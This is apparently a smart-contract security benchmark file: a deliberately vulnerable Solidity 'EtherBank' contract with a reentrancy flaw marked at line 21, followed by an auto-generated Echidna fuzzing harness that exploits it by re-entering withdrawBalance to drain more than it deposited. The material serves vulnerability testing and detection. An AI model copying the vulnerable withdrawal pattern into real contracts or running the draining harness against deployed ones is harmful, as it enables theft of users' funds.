/*
 * @source: https://github.com/seresistvanandras/EthBench/blob/master/Benchmark/Simple/reentrant.sol
 * @author: -
 * @vulnerable_at_lines: 21
 */

pragma solidity ^0.4.0;
contract EtherBank{
    mapping (address => uint) userBalances;
    function getBalance(address user) constant returns(uint) {  
		return userBalances[user];
	}

	function addToBalance() {  
		userBalances[msg.sender] += msg.value;
	}

	function withdrawBalance() {  
		uint amountToWithdraw = userBalances[msg.sender];
        // <yes> <report> REENTRANCY
		if (!(msg.sender.call.value(amountToWithdraw)())) { throw; }
		userBalances[msg.sender] = 0;
	}    
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
contract Victim {
    // Selfdestruct forces ETH into the target's balance directly at the EVM
    // level (bypasses any payable restriction on the target's functions),
    // guaranteeing there are "other people's funds" sitting in the bank.
    constructor(address target) public payable {
        selfdestruct(target);
    }
}

contract EchidnaHarness {
    EtherBank public bank;
    uint256 public deposited;
    uint256 public withdrawn;
    bool internal reentered;

    constructor() public payable {
        bank = new EtherBank();

        // Seed the bank with victim funds via selfdestruct so there is
        // always extra balance sitting in the contract, regardless of
        // whether the attacker itself can register a tracked balance.
        uint256 victimAmount = 3000;
        (new Victim).value(victimAmount)(address(bank));

        // Try to register a real tracked deposit for the attacker through
        // the actual public entry point. If the target's addToBalance()
        // rejects non-zero value (e.g. it is not marked payable), fall back
        // to a zero-value call so setup never reverts -- either way we make
        // a REAL external call to the target's public interface.
        uint256 attackerAmount = 1000;
        bool credited = address(bank).call.value(attackerAmount)(bytes4(keccak256("addToBalance()")));
        if (credited) {
            deposited = attackerAmount;
        } else {
            require(
                address(bank).call(bytes4(keccak256("addToBalance()"))),
                "SETUP: addToBalance() failed even with zero value"
            );
            deposited = 0;
        }

        require(address(bank).balance > deposited, "SETUP: no third-party funds");
        require(bank.getBalance(address(this)) == deposited, "SETUP: deposit not recorded");
    }

    function attack() public {
        reentered = false;
        bank.withdrawBalance();
        // An honest depositor can never withdraw more than it deposited.
        assert(withdrawn <= deposited);
    }

    function () public payable {
        withdrawn += msg.value;
        if (!reentered && address(bank).balance >= (deposited > 0 ? deposited : 1)) {
            reentered = true;
            bank.withdrawBalance(); // reenter before userBalances is zeroed
        }
    }
}
